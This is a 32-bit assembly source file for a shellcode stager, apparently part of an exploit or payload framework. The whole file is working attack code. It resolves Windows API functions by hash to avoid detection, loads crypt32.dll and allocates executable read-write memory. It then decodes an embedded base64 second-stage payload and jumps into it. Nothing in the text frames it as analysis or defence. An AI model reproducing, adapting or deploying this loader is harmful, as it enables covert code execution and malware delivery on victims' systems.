; b64_stager: second stage carried as base64 text. Loads crypt32.dll,
; decodes the text with CryptStringToBinaryA into fresh RWX memory and
; jumps to it. Needs the crypt32_base64 plugin (shipped in plugins/).
bits 32
%define LoadLibraryA   [ebp-0x04]
%define GetProcAddress [ebp-0x08]
%define VirtualAlloc   [ebp-0x0C]
%define CryptS2B       [ebp-0x10]
%define outlen         ebp-0x14

%macro RESOLVE 2
    push %2
    call find_api
    mov %1, eax
%endmacro

start:
    cld
    mov ebp, esp
    sub esp, 0x40
    RESOLVE LoadLibraryA, HASH_LOADLIBRARYA
    RESOLVE GetProcAddress, HASH_GETPROCADDRESS
    RESOLVE VirtualAlloc, HASH_VIRTUALALLOC
    call .c32
    db "crypt32.dll", 0
.c32:
    call LoadLibraryA
    call .fn
    db "CryptStringToBinaryA", 0
.fn:
    push eax
    call GetProcAddress
    mov CryptS2B, eax

    push 0x40                   ; PAGE_EXECUTE_READWRITE
    push 0x3000                 ; MEM_COMMIT|MEM_RESERVE
    push 0x1000
    push 0
    call VirtualAlloc
    mov edi, eax

    mov dword [outlen], 0x1000
    push 0                      ; pdwFlags
    push 0                      ; pdwSkip
    lea eax, [outlen]
    push eax                    ; pcbBinary
    push edi                    ; pbBinary
    push 1                      ; CRYPT_STRING_BASE64
    push 0                      ; cchString (0 = NUL-terminated)
    call .payload_end
%include "inc/_b64_payload.inc"
.payload_end:
    call CryptS2B
    jmp edi                     ; run the decoded stage

%include "inc/resolve.inc"
